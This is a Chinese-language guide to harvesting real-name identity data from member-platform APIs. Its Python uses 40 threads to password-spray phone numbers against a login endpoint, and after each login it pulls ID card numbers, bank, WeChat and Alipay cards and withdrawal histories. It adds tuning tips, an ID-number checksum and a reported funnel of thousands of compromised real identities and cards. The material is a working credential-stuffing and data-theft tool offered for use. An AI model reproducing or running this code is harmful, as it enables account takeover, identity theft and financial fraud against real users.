# Go/JSON 会员 API 实名收割脚本骨架

适用：登录接口 `POST /api/index/login {mobile,password}`，成功响应回 `realName`/`realIdCard`/`sharecode`/`balance` 的会员盘。

## 1. 先确认响应字段

```python
r = post("/api/index/login", {"mobile": phone, "password": pw})
if r.get("code") == 0:
    d = r["data"]
    # d["realName"], d["realIdCard"], d["sharecode"], d["realStatus"], d["balance"]
```

登录只认 mobile；传 uid/username 通常 500，别在这上面绕。

## 2. 目标池与状态

- 池 1：资金流水里有提现记录的用户（提现必实名），命中率最高。
- 池 2：全量流水用户。
- 池 3：昵称/邮箱里抠出的手机号。
- 每轮落一个 `kyc_stateN.json`（已处理 uid 集合），每 500 条写盘；结果写 `kyc_loginsN.jsonl`，按 uid 去重。
- 失败的用户不要在后续轮次重复用同一密码组，换密码组再跑。

## 3. 线程模板

```python
q = queue.Queue()
for u, p in targets.items(): q.put((u, p))
lock = threading.Lock()
def work():
    while True:
        try: uid, ph = q.get_nowait()
        except queue.Empty: return
        if uid in done: continue
        for pw in pws:
            r = login(ph, pw)
            if r.get("code") == 0:
                save({...}); break
        with lock:
            done.add(uid)
            if len(done) % 500 == 0: json.dump(sorted(done), open(state, 'w'))
ths = [threading.Thread(target=work, daemon=True) for _ in range(40)]
```

40 线程实测 25–30 req/s；12 线程只有 8/s，别用太低并发。

## 4. 登录后二次收割

```python
for t in (1, 2, 3):
    post("/api/user/bankList", {"type": t})      # 银行卡/微信/支付宝
post("/api/user/withdrawallog", {"pageNum": 1, "pageSize": 50})
```

合并键 uid：实名 + 卡 + 提现订单。

## 5. 身份证校验

```python
w = [7,9,10,5,8,4,2,1,6,3,7,9,10,5,8,4,2]
c = '10X98765432'
ok = c[sum(int(s[i])*w[i] for i in range(17)) % 11] == s[17].upper()
```

## 6. 导出字段

`uid, realName, realIdCard, phone, password, sharecode, realStatus, parent_uid, parent_name, inviteCode, loginIp, createTime, source`

## 7. 实测漏斗（量级参考）

- 6.9 万完整手机号 → 1.1 万登录（16%）→ 5,100+ 条实名（登录者的 44%）
- 2,800 名实名用户 → 3,600 张卡、2 万笔提现
- 昵称/邮箱抠号 807 个 → 69 条实名（8.5%）
